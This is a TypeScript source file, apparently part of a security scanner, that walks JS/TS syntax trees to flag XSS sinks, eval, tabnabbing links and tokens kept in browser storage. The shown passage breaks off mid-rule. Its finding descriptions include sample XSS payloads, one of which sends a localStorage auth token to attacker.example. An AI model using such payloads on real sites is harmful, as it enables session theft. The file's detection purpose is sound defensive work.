import type { CodeQualitySignal, IngestedFile, ScanMode } from '../../shared/types';
import {
  getMemberName,
  getStringValue,
  nodeCol,
  nodeLine,
  nodeText,
  parseSourceAst,
  walkAst,
  type AstNode,
} from './astParser';
import { ASKS_CALLER_INLINE } from './crossFileAuthAnalyzer';
import { buildCodeEvidence } from './evidenceHelper';
import type { RawDetection } from './layer1ConfigSecrets';
import { getRulePerspectives } from './threatMappingRegistry';
import { findEjsUnescapedOutput } from './ejsTemplateRules';
import { EjsOrigins } from './ejsValueOrigins';
import { extendedFinding, findExtendedAstHits, onlyPeeksAtToken } from './extendedRules';
import { isNotShipped } from './filePurpose';
import { MarkupSafety } from './jsMarkupSafety';
import { runJsSecurityRules } from './jsSecurityRules';
import { queryResultIsSent } from './jsUserRecords';
import { isFixedReply } from './fixedReplies';
import { boundToCaller } from './ownerBinding';

const JS_TS_EXTENSIONS = ['.ts', '.tsx', '.js', '.jsx', '.mjs', '.cjs'];

const NOSQL_QUERY_METHODS = new Set([
  'find',
  'findOne',
  'findOneAndUpdate',
  'findOneAndDelete',
  'findOneAndReplace',
  'updateOne',
  'updateMany',
  'deleteOne',
  'deleteMany',
  'replaceOne',
  'countDocuments',
]);

function isConstantLiteralExpr(node: AstNode | null | undefined): boolean {
  if (!node) return false;
  if (
    node.type === 'StringLiteral' ||
    node.type === 'NumericLiteral' ||
    node.type === 'BooleanLiteral' ||
    node.type === 'NullLiteral'
  ) {
    return true;
  }
  if (node.type === 'TemplateLiteral') {
    const exprs = (node.expressions as AstNode[] | undefined) || [];
    return exprs.length === 0 || exprs.every((e) => isConstantLiteralExpr(e));
  }
  if (node.type === 'BinaryExpression') {
    return (
      isConstantLiteralExpr(node.left as AstNode) &&
      isConstantLiteralExpr(node.right as AstNode)
    );
  }
  if (node.type === 'UnaryExpression') {
    return isConstantLiteralExpr(node.argument as AstNode);
  }
  if (node.type === 'ArrayExpression') {
    const els = (node.elements as (AstNode | null)[] | undefined) || [];
    return els.every((el) => el === null || isConstantLiteralExpr(el));
  }
  if (node.type === 'ObjectExpression') {
    const props = (node.properties as AstNode[] | undefined) || [];
    return props.every(
      (p) => p.type === 'ObjectProperty' && !p.computed && isConstantLiteralExpr(p.value as AstNode),
    );
  }
  return false;
}

function isScalarCoercedExpr(code: string, node: AstNode | null | undefined): boolean {
  if (!node) return false;
  if (isConstantLiteralExpr(node)) return true;
  if (node.type === 'CallExpression') {
    const calleeName = nodeText(code, node.callee as AstNode);
    if (/^(?:String|Number|Boolean|parseInt|parseFloat|ObjectId|mongoSanitize|sanitizeFilter|sanitize)$/.test(calleeName)) {
      return true;
    }
    if (/(?:\.toString|mongoSanitize|sanitize|escapeRegExp)$/.test(calleeName)) {
      return true;
    }
  }
  if (node.type === 'NewExpression') {
    const calleeName = nodeText(code, node.callee as AstNode);
    if (/ObjectId$/.test(calleeName)) return true;
  }
  return false;
}

/** Express route parameters are always strings, so they cannot carry query operators. */
function onlyRouteParams(code: string, node: AstNode): boolean {
  const text = nodeText(code, node);
  return /\breq\.params\b/.test(text) && !/\breq\.(?:body|query|headers|cookies)\b/.test(text);
}

function hasDirectUntrustedRequestRef(code: string, node: AstNode | null | undefined): boolean {
  if (!node) return false;
  const txt = nodeText(code, node);
  return /\breq\.(?:body|query|params|headers|cookies)\b/.test(txt);
}

function hasDirectDomSourceRef(code: string, node: AstNode | null | undefined): boolean {
  if (!node) return false;
  const txt = nodeText(code, node);
  return /\b(?:window\.location|location\.(?:search|hash|href)|URLSearchParams|document\.cookie|event\.data)\b/.test(txt);
}

function containsHtmlSanitizer(code: string, node: AstNode | null | undefined): boolean {
  if (!node) return false;
  const txt = nodeText(code, node);
  return /\b(?:DOMPurify\.sanitize|sanitizeHtml|xss\s*\(|escapeHtml)\b/i.test(txt);
}

function hasScalarTypeGuardInFile(code: string, exprText: string): boolean {
  const escaped = exprText.trim().replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  if (!escaped) return false;
  const guardRe = new RegExp(
    `typeof\\s+${escaped}\\s*(?:===?|!==?)\\s*['"](?:string|number|boolean)['"]`,
  );
  return guardRe.test(code);
}

function getExt(filePath: string): string {
  const lower = filePath.toLowerCase();
  const idx = lower.lastIndexOf('.');
  return idx >= 0 ? lower.slice(idx) : '';
}

function classifyFileLayer(file: IngestedFile): 'frontend' | 'backend' | 'shared' {
  const lower = file.path.toLowerCase();
  const ext = getExt(file.path);
  if (
    ext === '.tsx' ||
    ext === '.jsx' ||
    lower.includes('/client/') ||
    lower.includes('/frontend/') ||
    lower.includes('/components/') ||
    lower.includes('/pages/')
  ) {
    return 'frontend';
  }
  if (
    lower.includes('/server/') ||
    lower.includes('/backend/') ||
    lower.includes('/routes/') ||
    lower.includes('/controllers/') ||
    lower.includes('/api/') ||
    /\b(?:express|child_process|jsonwebtoken|multer|pg|mongoose)\b/.test(file.content)
  ) {
    return 'backend';
  }
  return 'shared';
}

/**
 * Minified bundles and library distributions are third-party build output: code rules on them
 * report the library, not the project. Secret and dependency scanning still read these files.
 */
function isThirdPartyBuild(content: string): boolean {
  if (content.length / content.split('\n').length > 200) return true;
  // The helpers a bundler writes at the top of its output.
  if (/^\s*(?:(?:"use strict"|'use strict');\s*)?(?:\(\(\) => \{|\(function ?\(\) ?\{)?\s*(?:var __(?:create|defProp|getOwnPropNames|commonJS|webpack_modules__) =|\/\*{6}\/)|^\(function webpackUniversalModuleDefinition\(/.test(content.slice(0, 400))) return true;
  const banner = /^\s*(\/\*[\s\S]*?\*\/)/.exec(content.slice(0, 1000))?.[1] ?? '';
  return /^\/\*!|@preserve|@license/.test(banner) && /\bv?\d+\.\d+(?:\.\d+)?\b/.test(banner);
}

const TOKEN_NAME = /(?:token|jwt|bearer|credentials?|password|passwd|secret|api_?key|auth|session(?:_?(?:id|data|info))?|\bsid)$/i;
/** What an entry named after a session or a login often really holds: a setting, an address, a time. */
const NOT_A_TOKEN = /(?:^|_)(?:id|url|server|host|name|email)$|(?:Id|Url|Server|Host|Name|Email|At|Count|Method|Mode|Type|Status|State)$|^(?:now|length|toString|filter|map)$/;

/** The name that tells what a stored value is: `JSON.stringify(session)` is `session`, `config.token || ''` is `token`. */
function storedName(node: AstNode | undefined): string {
  if (!node) return '';
  if (node.type === 'Identifier') return String(node.name);
  if (/^(?:TS\w+Expression|AwaitExpression|SpreadElement)$/.test(node.type)) return storedName((node.expression ?? node.argument) as AstNode);
  if (node.type === 'LogicalExpression') return storedName(node.left as AstNode);
  if (node.type === 'TemplateLiteral') return storedName((node.expressions as AstNode[])[0]);
  if (/^(?:Optional)?MemberExpression$/.test(node.type)) return getMemberName(node) ?? '';
  if (node.type === 'ObjectExpression') {
    const secret = (node.properties as AstNode[]).find((p) => p.type === 'ObjectProperty' && TOKEN_NAME.test(String((p.key as AstNode).name ?? '')) && !isConstantLiteralExpr(p.value as AstNode));
    return secret ? String((secret.key as AstNode).name) : '';
  }
  if (/^(?:Optional)?CallExpression$/.test(node.type)) {
    const callee = node.callee as AstNode;
    const name = getMemberName(callee) ?? String(callee.name ?? '');
    const first = (node.arguments as AstNode[])[0];
    if (/^(?:stringify|String|getItem|encrypt|btoa)$/.test(name)) return getStringValue(first) ?? storedName(first);
    return /^(?:trim|toString)$/.test(name) ? storedName(callee.object as AstNode) : name;
  }
  return '';
}

/** `setItem('sessionExpired', '1')` and `setItem('auth_method', method)` store no token; `setItem(KEY, JSON.stringify(session))` does. */
/** `forSession`, `LIBRARY_SESSION` and `sessionKey` are about the browser session; a sign-in is called `session` or `userSession`. */
const OTHER_SESSION = (name: string) => /session(?:_?(?:data|info))?$/i.test(name) &&
  !/^(?:(?:user|auth|login|my|app|current|admin|web|access|saved|stored|new|supabase|customer|member|sb)_?)?session(?:_?(?:data|info))?$/i.test(name);

function storesToken(code: string, key: AstNode, value: AstNode): boolean {
  const flag = (n: AstNode): boolean => /^(?:BooleanLiteral|NumericLiteral|NullLiteral|UnaryExpression)$/.test(n.type)
    || (n.type === 'BinaryExpression' && n.operator !== '+')
    || (n.type === 'ConditionalExpression' && [n.consequent, n.alternate].every((b) => isConstantLiteralExpr(b as AstNode)))
    || /^['"`](?:[01]|true|false|yes|no)?['"`]$/.test(nodeText(code, n));
  if (flag(value)) return false;
  const name = storedName(value);
  if (TOKEN_NAME.test(name) && !OTHER_SESSION(name)) return true;
  if (key.type === 'Identifier' && key.name === 'sessionKey') return false;
  // `TOKEN_STORAGE_KEY` is the entry's name in a constant.
  const entry = getStringValue(key) ?? (getMemberName(key) ?? String(key.name ?? '')).replace(/_?(?:storage|local)?_?key$/i, '');
  return /session_?id$/i.test(entry) || (TOKEN_NAME.test(entry) && !OTHER_SESSION(entry) && !NOT_A_TOKEN.test(name));
}

/** Every interpolated part of a `$where` string is a number, so it cannot carry script. */
function isNumericOnlyString(code: string, node: AstNode): boolean {
  if (node.type === 'StringLiteral' || node.type === 'NumericLiteral') return true;
  if (node.type === 'TemplateLiteral') return ((node.expressions as AstNode[]) || []).every((e) => isNumericOnlyString(code, e));
  if (node.type === 'BinaryExpression') {
    return isNumericOnlyString(code, node.left as AstNode) && isNumericOnlyString(code, node.right as AstNode);
  }
  if (node.type === 'CallExpression') return /^(?:parseInt|parseFloat|Number)$/.test(String((node.callee as AstNode).name));
  return node.type === 'Identifier' &&
    new RegExp(`\\b(?:const|let|var)\\s+${String(node.name).replace(/\$/g, '\\$')}\\s*=\\s*(?:parseInt|parseFloat|Number)\\s*\\(`).test(code);
}

/** `typeof req.body.price === 'number' ? req.body.price : product.price`: the client may replace a server value. */
function clientOverride(name: string, value: string): string | null {
  if (!/\?\??|\|\|/.test(value) || /^(?:await\b|\{|\[)/.test(value)) return null;
  const field = /\b(?:req|request)\.body\.(\w+)\s*(?:\|\||\?\?|:)/.exec(value)?.[1];
  if (field !== name) return null;
  if (/^(?:paymentStatus|orderStatus|isPaid|shippingCost|shippingFee|discount\w*|totalPrice|totalAmount)$/.test(name)) return name;
  // A price falling back to a stored one; a plain default is just an optional input.
  return name === 'price' && /(?:\|\||\?\?|:)\s*\w+\.\w*[Pp]rice\b/.test(value) ? name : null;
}

export function runLayer2AstAnalysis(
  files: IngestedFile[],
  mode: ScanMode,
): {
  detections: RawDetection[];
  codeQualitySignals: CodeQualitySignal[];
  frontendFilesAnalyzed: number;
  backendFilesAnalyzed: number;
  filesParsedSuccessfully: number;
  filesParsedUnsuccessfully: number;
} {
  const detections: RawDetection[] = [];
  const codeQualitySignals: CodeQualitySignal[] = [];
  let frontendFilesAnalyzed = 0;
  let backendFilesAnalyzed = 0;
  let filesParsedSuccessfully = 0;
  let filesParsedUnsuccessfully = 0;
  let cqSeq = 1;

  const blockHashes = new Map<string, { file: string; line: number }>();
  const markup = new MarkupSafety(files);
  const origins = new EjsOrigins(files, markup);

  for (const file of files) {
    const ext = getExt(file.path);
    if (ext === '.ejs') {
      detections.push(...findEjsUnescapedOutput(file, origins));
      frontendFilesAnalyzed++;
      filesParsedSuccessfully++;
      continue;
    }
    if (!JS_TS_EXTENSIONS.includes(ext)) continue;

    const layer = classifyFileLayer(file);
    const runFrontendChecks = (mode === 'frontend' || mode === 'fullstack') && layer !== 'backend' && !isNotShipped(file.path);
    const runBackendChecks = (mode === 'backend' || mode === 'fullstack') && layer !== 'frontend';

    if (!runFrontendChecks && !runBackendChecks) continue;
    if (isThirdPartyBuild(file.content)) continue;

    const ast = parseSourceAst(file.content, file.path);
    if (!ast) {
      filesParsedUnsuccessfully++;
      continue;
    }
    filesParsedSuccessfully++;

    if (runFrontendChecks) frontendFilesAnalyzed++;
    if (runBackendChecks) backendFilesAnalyzed++;

    const lines = file.content.split(/\r?\n/);

    const reportedWhere = new Set<AstNode>();
    const addDetection = (
      partial: Omit<RawDetection, 'engine' | 'file' | 'evidence'> & { node: AstNode; note?: string },
    ) => {
      const line = nodeLine(partial.node);
      const col = nodeCol(partial.node);
      const { node: _node, note, ...rest } = partial;
      detections.push({
        ...rest,
        engine: 'Layer 2 — TypeScript/JS AST Analyzer',
        file: file.path,
        line,
        column: col,
        evidence: buildCodeEvidence(file, line, 'Layer 2 — TypeScript/JS AST Analyzer', {
          column: col,
          note,
        }),
      });
    };

    const pushQualitySignal = (
      category: CodeQualitySignal['category'],
      title: string,
      node: AstNode,
      explanation: string,
      recommendation: string,
    ) => {
      const line = nodeLine(node);
      codeQualitySignals.push({
        id: `CQ-${String(cqSeq++).padStart(3, '0')}`,
        title,
        category,
        file: file.path,
        line,
        snippet: (lines[line - 1] ?? '').trim().slice(0, 180),
        explanation,
        recommendation,
      });
    };

    let anyTypeCount = 0;

    // Track local variables explicitly sanitized for HTML context (e.g., const clean = DOMPurify.sanitize(raw))
    const htmlSanitizedVars = new Set<string>();
    if (runFrontendChecks) {
      walkAst(ast, (n) => {
        if (n.type === 'VariableDeclarator') {
          const id = n.id as AstNode | undefined;
          const init = n.init as AstNode | undefined;
          if (id?.type === 'Identifier' && typeof id.name === 'string' && init && containsHtmlSanitizer(file.content, init)) {
            htmlSanitizedVars.add(id.name);
          }
        }
      });
    }

    // `let msg = ''; if (x) msg = '<b>a</b>';`: every value the name ever holds is written in the code.
    const constantOnly = new Map<string, boolean>();
    const assigned = (target: AstNode | undefined, value: AstNode | undefined) => {
      if (target?.type === 'Identifier') constantOnly.set(String(target.name), constantOnly.get(String(target.name)) !== false && (!value || isConstantLiteralExpr(value)));
      else if (target) walkAst(target, (t) => { if (t.type === 'Identifier') constantOnly.set(String(t.name), false); });
    };
    if (runFrontendChecks && /(?:inner|outer|Adjacent)HTML|document\.write/.test(file.content)) {
      walkAst(ast, (n) => {
        if (n.type === 'VariableDeclarator') assigned(n.id as AstNode, n.init as AstNode | undefined);
        else if (n.type === 'AssignmentExpression') { if ((n.left as AstNode).type !== 'MemberExpression') assigned(n.left as AstNode, n.right as AstNode); }
        else if (/^For(?:Of|In)Statement$/.test(n.type)) assigned((((n.left as AstNode).declarations as AstNode[] | undefined)?.[0].id ?? n.left) as AstNode, n);
        for (const param of (n.params as AstNode[] | undefined) ?? []) assigned(param, param);
      });
    }

    /** `this.setHtml = function (html) { node.innerHTML = html; }` only names the DOM property; its callers are judged. */
    const domSetters = new Set<AstNode>();
    if (runFrontendChecks && /innerHTML/.test(file.content)) {
      walkAst(ast, (n, parent) => {
        const member = n.type === 'FunctionExpression' && parent?.type === 'AssignmentExpression' ? getMemberName(parent.left as AstNode)
          : /^(?:ObjectMethod|ClassMethod)$/.test(n.type) ? String((n.key as AstNode).name ?? '')
            : n.type === 'FunctionExpression' && parent?.type === 'ObjectProperty' ? String((parent.key as AstNode).name ?? '') : null;
        const params = (n.params as AstNode[] | undefined)?.map((x) => String(x.name ?? '')) ?? [];
        if (member === null || !params.some((x) => x && (/html/i.test(member) || /html$/i.test(x)))) return;
        walkAst(n.body as AstNode, (a) => {
          if (a.type === 'AssignmentExpression' && (a.right as AstNode).type === 'Identifier' && params.includes(String((a.right as AstNode).name))) domSetters.add(a);
        });
      });
    }

    const isSanitizedHtmlExpr = (expr: AstNode | null | undefined): boolean => {
      if (!expr) return false;
      if (containsHtmlSanitizer(file.content, expr)) return true;
      return expr.type === 'Identifier' && (htmlSanitizedVars.has(String(expr.name)) || constantOnly.get(String(expr.name)) === true);
    };

    walkAst(ast, (node, parent) => {
      // =====================================================
      // FRONTEND SECURITY CHECKS
      // =====================================================
      if (runFrontendChecks) {
        // 1. dangerouslySetInnerHTML (distinguishes constant HTML, DOMPurify, direct DOM source, and unknown dynamic source)
        if (node.type === 'JSXAttribute') {
          const attrName = (node.name as AstNode | undefined)?.name;
          if (attrName === 'dangerouslySetInnerHTML') {
            const valNode = node.value as AstNode | undefined;
            const valText = nodeText(file.content, valNode);
            let htmlExpr: AstNode | undefined;
            if (valNode?.type === 'JSXExpressionContainer') {
              const expr = valNode.expression as AstNode | undefined;
              if (expr?.type === 'ObjectExpression') {
                const props = (expr.properties as AstNode[] | undefined) || [];
                const htmlProp = props.find(
                  (p) => p.type === 'ObjectProperty' && ((p.key as AstNode | undefined)?.name === '__html' || getStringValue(p.key as AstNode) === '__html'),
                );
                htmlExpr = htmlProp?.value as AstNode | undefined;
              } else {
                htmlExpr = expr;
              }
            }

            // A style sheet written this way runs no script.
            const isStyle = parent?.type === 'JSXOpeningElement' && (parent.name as AstNode).name === 'style';
            const isConstHtml = isStyle || (htmlExpr ? isConstantLiteralExpr(htmlExpr) || markup.isSafe(file.path, file.content, htmlExpr) : false);
            const isSanitized = /DOMPurify\.sanitize|sanitizeHtml|escapeHtml/i.test(valText) || isSanitizedHtmlExpr(htmlExpr);
            if (!isConstHtml && !isSanitized) {
              const isDirectDom = hasDirectDomSourceRef(file.content, htmlExpr || valNode);
              const line = nodeLine(node);
              addDetection({
                node,
                ruleId: 'FE-XSS-DANGEROUS-HTML',
                vulnFamily: 'dom-xss',
                sinkKey: `dom-xss:dangerouslySetInnerHTML:line:${line}`,
                title: 'Unsanitized HTML Rendering via dangerouslySetInnerHTML',
                description:
                  'React `dangerouslySetInnerHTML` renders dynamic raw HTML directly into the DOM without a detected HTML sanitizer.',
                vulnerabilityCategory: 'Cross-Site Scripting (XSS)',
                cweId: 'CWE-79',
                owaspCategory: 'A03:2021 Injection',
                severity: 'High',
                confidence: isDirectDom ? 'High' : 'Medium',
                verificationStatus: isDirectDom ? 'Strong Evidence' : 'Needs Review',
                verificationRationale: isDirectDom
                  ? 'AST confirmed direct browser-controlled DOM source flowing into `dangerouslySetInnerHTML` without sanitization.'
                  : 'AST detected dynamic variable passed to `dangerouslySetInnerHTML` without `DOMPurify.sanitize`. Verify whether the input can be influenced by users or external APIs.',
                line,
                perspectives: getRulePerspectives('FE-DANGEROUS-HTML'),
                userFriendlyExplanation:
                  'This component inserts raw HTML directly into the page. If any part of that text comes from a user, database, or external API, an attacker can sneak in a `<script>` or event handler that runs inside other visitors’ browsers.',
                technicalExplanation:
                  'Using `dangerouslySetInnerHTML` bypasses React’s automatic text escaping. Without strict sanitization (such as DOMPurify), attacker-controlled markup achieves DOM-based or stored XSS.',
                attackScenario:
                  'An attacker saves `<img src=x onerror="fetch(\'https://attacker.example?t=\'+localStorage.auth_token)">` into a profile bio; every user viewing the card executes the injected JavaScript.',
                potentialImpact: 'Session token theft, unauthorized actions performed as the victim user, and defacement.',
                recommendedRemediation:
                  'Render plain text as standard JSX children whenever possible. If rich HTML is strictly required, sanitize it with `DOMPurify.sanitize(html)` right before rendering.',
                remediationExample: {
                  beforeLabel: 'Sanitized HTML rendering',
                  afterCode:
                    'import DOMPurify from "dompurify";\n<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(htmlBio) }} />',
                },
                verificationMethod:
                  'Verify untrusted markup is rendered as escaped text or sanitized via DOMPurify with unit tests covering `<img onerror=...>` payloads.',
                references: [
                  { standard: 'CWE', id: 'CWE-79', label: 'Improper Neutralization of Input During Web Page Generation' },
                  { standard: 'OWASP', id: 'A03:2021', label: 'Injection (XSS)' },
                ],
                affectedComponents: ['Frontend UI Component'],
              });
            }
          }
        }

        // 1b. Direct DOM HTML injection sinks: innerHTML / outerHTML assignments
        if (node.type === 'AssignmentExpression') {
          const left = node.left as AstNode | undefined;
          const right = node.right as AstNode | undefined;
          if (left?.type === 'MemberExpression') {
            const prop = getMemberName(left);
            if ((prop === 'innerHTML' || prop === 'outerHTML') && right && !domSetters.has(node) && !isConstantLiteralExpr(right) && !isSanitizedHtmlExpr(right)
              && !/(?:style|css)(?:s|El|Element|Tag|Node|Sheet)?$/i.test(nodeText(file.content, left.object as AstNode)) && !markup.isSafe(file.path, file.content, right) && !isFixedReply(files, file.content, right.start!, nodeText(file.content, right))) {
              const isDirectDom = hasDirectDomSourceRef(file.content, right);
              const line = nodeLine(node);
              addDetection({
                node,
                ruleId: 'FE-DOM-XSS',
                vulnFamily: 'dom-xss',
                sinkKey: `dom-xss:${prop}:line:${line}`,
                title: `Dynamic HTML Assigned to DOM \`${prop}\` Sink`,
                description: `Dynamic expression assigned directly to \`${prop}\` without HTML sanitization.`,
                vulnerabilityCategory: 'DOM-Based Cross-Site Scripting (XSS)',
                cweId: 'CWE-79',
                owaspCategory: 'A03:2021 Injection',
                severity: 'High',
                confidence: isDirectDom ? 'High' : 'Medium',
                verificationStatus: isDirectDom ? 'Strong Evidence' : 'Needs Review',
                verificationRationale: isDirectDom
                  ? `AST confirmed untrusted DOM source assigned directly to \`${prop}\` without sanitization.`
                  : `AST detected dynamic expression assigned to \`${prop}\` without \`DOMPurify.sanitize\`. Confirm whether the value originates from untrusted input.`,
                line,
                perspectives: getRulePerspectives('FE-DOM-XSS'),
                userFriendlyExplanation:
                  `Assigning dynamic text to \`${prop}\` tells the browser to parse it as live HTML. If the value comes from the URL, user input, or an API, malicious JavaScript can run in the victim’s browser.`,
                technicalExplanation:
                  `Writing unsanitized dynamic data to \`${prop}\` triggers HTML parsing and executes inline event handlers or injected markup in the application origin.`,
                attackScenario:
                  'An attacker crafts a link with `?q=<img src=x onerror=alert(document.domain)>` and sends it to a logged-in user.',
                potentialImpact: 'Client-side script execution, session token theft, and unauthorized actions in the victim’s browser.',
                recommendedRemediation:
                  'Use `textContent` for plain text, or sanitize HTML explicitly with `DOMPurify.sanitize(value)` before assigning to `innerHTML`.',
                remediationExample: {
                  beforeLabel: 'Safe DOM text rendering',
                  afterCode: 'element.textContent = untrustedText;\n// Or if rich HTML is required:\nelement.innerHTML = DOMPurify.sanitize(untrustedHtml);',
                },
                verificationMethod: 'Verify DOM rendering uses `textContent` or `DOMPurify.sanitize` and test with `<img src=x onerror=...>`.',
                references: [
                  { standard: 'CWE', id: 'CWE-79', label: 'Improper Neutralization of Input During Web Page Generation' },
                  { standard: 'OWASP', id: 'A03:2021', label: 'Injection (XSS)' },
                ],
                affectedComponents: ['Browser DOM Sink'],
              });
            }
          }
        }

        // 1c. insertAdjacentHTML / document.write / document.writeln (including optional chaining `?.`)
        if (node.type === 'CallExpression' || node.type === 'OptionalCallExpression') {
          const callee = node.callee as AstNode | undefined;
          const args = (node.arguments as AstNode[] | undefined) || [];
          const isMember = callee?.type === 'MemberExpression' || callee?.type === 'OptionalMemberExpression';
          const mName = isMember ? getMemberName(callee) : null;
          const objName = isMember ? nodeText(file.content, callee.object as AstNode) : '';
          let htmlArg: AstNode | undefined;
          let sinkLabel = '';

          if (mName === 'insertAdjacentHTML' && args.length >= 2) {
            htmlArg = args[1];
            sinkLabel = 'insertAdjacentHTML';
          } else if ((mName === 'write' || mName === 'writeln') && objName === 'document' && args.length >= 1) {
            htmlArg = args[0];
            sinkLabel = `document.${mName}`;
          }

          if (htmlArg && !isConstantLiteralExpr(htmlArg) && !isSanitizedHtmlExpr(htmlArg) && !markup.isSafe(file.path, file.content, htmlArg)) {
            const isDirectDom = hasDirectDomSourceRef(file.content, htmlArg);
            const line = nodeLine(node);
            addDetection({
              node,
              ruleId: 'FE-DOM-XSS',
              vulnFamily: 'dom-xss',
              sinkKey: `dom-xss:${sinkLabel}:line:${line}`,
              title: `Unsanitized Dynamic HTML Passed to \`${sinkLabel}()\``,
              description: `Dynamic HTML content is injected via \`${sinkLabel}()\` without detected sanitization.`,
              vulnerabilityCategory: 'DOM-Based Cross-Site Scripting (XSS)',
              cweId: 'CWE-79',
              owaspCategory: 'A03:2021 Injection',
              severity: 'High',
              confidence: isDirectDom ? 'High' : 'Medium',
              verificationStatus: isDirectDom ? 'Strong Evidence' : 'Needs Review',
              verificationRationale: isDirectDom
                ? `AST confirmed browser-controlled source flowing into \`${sinkLabel}()\` without HTML sanitization.`
                : `AST detected dynamic input in \`${sinkLabel}()\` without sanitization; verify data provenance.`,
              line,
              perspectives: getRulePerspectives('FE-DOM-XSS'),
              userFriendlyExplanation:
                `Calling \`${sinkLabel}()\` with dynamic text inserts raw HTML into the page, which can run attacker-supplied scripts if any part comes from untrusted data.`,
              technicalExplanation:
                `\`${sinkLabel}()\` parses its string argument as raw HTML markup in the current DOM origin.`,
              attackScenario: 'Untrusted URL or postMessage data injected into `document.write()` executes arbitrary JavaScript.',
              potentialImpact: 'Client-side XSS, account takeover, and phishing overlays.',
              recommendedRemediation:
                'Avoid `document.write()` completely; use `document.createElement()` + `textContent`, or sanitize with `DOMPurify.sanitize()`.',
              verificationMethod: 'Confirm dynamic values are escaped or sanitized before DOM insertion.',
              references: [{ standard: 'CWE', id: 'CWE-79', label: 'Improper Neutralization of Input During Web Page Generation' }],
              affectedComponents: ['Browser DOM Sink'],
            });
          }
        }

        // 1d. Frontend dynamic eval / new Function (only when backend pass won't also inspect this file)
        if (!runBackendChecks && (node.type === 'CallExpression' || node.type === 'NewExpression')) {
          const callee = node.callee as AstNode | undefined;
          const args = (node.arguments as AstNode[] | undefined) || [];
          const calleeName = callee?.type === 'Identifier' ? String(callee.name) : '';
          if (
            ((node.type === 'CallExpression' && calleeName === 'eval') || calleeName === 'Function') &&
            args.length >= 1 &&
            args.some((a) => !isConstantLiteralExpr(a))
          ) {
            const isDirectDom = args.some((a) => hasDirectDomSourceRef(file.content, a));
            const line = nodeLine(node);
            addDetection({
              node,
              ruleId: 'FE-EVAL-EXEC',
              vulnFamily: 'dynamic-code-execution',
              sinkKey: `exec:${calleeName}:line:${line}`,
              title: `Client-Side Dynamic Code Execution via \`${calleeName}()\``,
              description: `Non-constant expression passed to \`${calleeName}()\` in client-side code.`,
              vulnerabilityCategory: 'Client-Side Code Injection / XSS',
              cweId: 'CWE-95',
              owaspCategory: 'A03:2021 Injection',
              severity: isDirectDom ? 'Critical' : 'High',
              confidence: isDirectDom ? 'High' : 'Medium',
              verificationStatus: isDirectDom ? 'Strong Evidence' : 'Needs Review',
              verificationRationale: isDirectDom
                ? `AST confirmed browser-controlled DOM source passed directly into \`${calleeName}()\`.`
                : `AST detected dynamic input in client-side \`${calleeName}()\`. Verify input provenance.`,
              line,
              perspectives: getRulePerspectives('FE-EVAL-EXEC', { isFrontend: true }),
              userFriendlyExplanation:
                `Running dynamic strings through \`${calleeName}()\` in the browser executes arbitrary JavaScript and breaks Content Security Policy protections.`,
              technicalExplanation:
                'Dynamic code evaluation in browser scripts turns untrusted input into immediate DOM XSS.',
              attackScenario: 'Attacker-controlled URL or postMessage data is evaluated directly as JavaScript.',
              potentialImpact: 'Client-side XSS and session hijacking.',
              recommendedRemediation: 'Use `JSON.parse()` or explicit safe parsers instead of `eval()`/`new Function()`.',
              verificationMethod: 'Remove `eval()` and `new Function()` from client components.',
              references: [{ standard: 'CWE', id: 'CWE-95', label: 'Eval Injection' }],
              affectedComponents: ['Frontend Script'],
            });
          }
        }

        // 2. target="_blank" without rel="noopener"
        if (node.type === 'JSXOpeningElement') {
          const tag = (node.name as AstNode | undefined)?.name;
          if (tag === 'a') {
            const attrs = (node.attributes as AstNode[] | undefined) || [];
            let hasBlank = false;
            let hasNoopener = false;
            let chosenByData = false;
            for (const attr of attrs) {
              if (attr.type !== 'JSXAttribute') continue;
              const name = (attr.name as AstNode | undefined)?.name;
              const val = nodeText(file.content, attr.value as AstNode);
              if (name === 'target' && /_blank/.test(val)) hasBlank = true;
              if (name === 'rel' && /noopener|noreferrer/.test(val)) hasNoopener = true;
              // A link the author wrote, or one that starts with a fixed address, leads to a site the author picked.
              if (name === 'href') chosenByData = !/^(?:\{\s*)?['"`](?:[a-z]+:|[^$]|\$(?!\{))/i.test(val) && !/^\{\s*[A-Z][A-Z0-9_.]*\s*\}$/.test(val);
            }
            if (hasBlank && !hasNoopener && chosenByData) {
              addDetection({
                node,
                ruleId: 'FE-TABNABBING',
                vulnFamily: 'unsafe-target-blank',
                title: 'External Link Uses target="_blank" Without rel="noopener noreferrer"',
                description: 'Anchor element opens a new browsing context without explicitly isolating `window.opener`.',
                vulnerabilityCategory: 'Browser Security Configuration',
                cweId: 'CWE-1022',
                owaspCategory: 'A05:2021 Security Misconfiguration',
                severity: 'Low',
                // Browsers have cut `window.opener` off by themselves since 2021, so this is advice for older ones.
                confidence: 'Low',
                verificationStatus: 'Needs Review',
                verificationRationale: 'The link target comes from data and the `<a>` element has no `rel`. Current browsers isolate the opener by default.',
                line: nodeLine(node),
                perspectives: [
                  { perspective: 'user', categoryCode: 'UT-07', categoryName: 'Malicious Browser Execution' },
                  { perspective: 'hacker', categoryCode: 'HT-05', categoryName: 'Browser & Client-Side Exploitation' },
                ],
                userFriendlyExplanation:
                  'Opening external links in a new tab without `rel="noopener noreferrer"` can allow older browsers or embedded webviews to let the destination site interact with your app’s tab or receive referrer headers.',
                technicalExplanation:
                  'Explicitly declaring `rel="noopener noreferrer"` guarantees opener isolation and prevents referrer leakage across all browsers and embedded contexts.',
                attackScenario: 'A compromised partner page redirects the originating tab to a phishing login page.',
                potentialImpact: 'Phishing risk and referrer metadata disclosure.',
                recommendedRemediation: 'Add `rel="noopener noreferrer"` to every `target="_blank"` link.',
                verificationMethod: 'Verify the rendered `<a>` tag includes `rel="noopener noreferrer"`.',
                references: [{ standard: 'CWE', id: 'CWE-1022', label: 'Use of Web Link to Untrusted Target with window.opener Access' }],
                affectedComponents: ['Frontend UI Component'],
              });
            }
          }
        }

        // 3. Storing authentication tokens in localStorage / sessionStorage (including window.localStorage)
        if (node.type === 'CallExpression') {
          const callee = node.callee as AstNode | undefined;
          const args = (node.arguments as AstNode[] | undefined) || [];
          if (callee?.type === 'MemberExpression' && getMemberName(callee) === 'setItem' && args.length >= 2) {
            const storageObj = nodeText(file.content, callee.object as AstNode);
            if (/^(?:(?:window|globalThis|self)\.)?(?:localStorage|sessionStorage)$/.test(storageObj)) {
              if (storesToken(file.content, args[0], args[1])) {
                addDetection({
                  node,
                  ruleId: 'FE-TOKEN-WEBSTORAGE',
                  vulnFamily: 'token-in-webstorage',
                  title: 'Authentication Token Stored in Browser Web Storage',
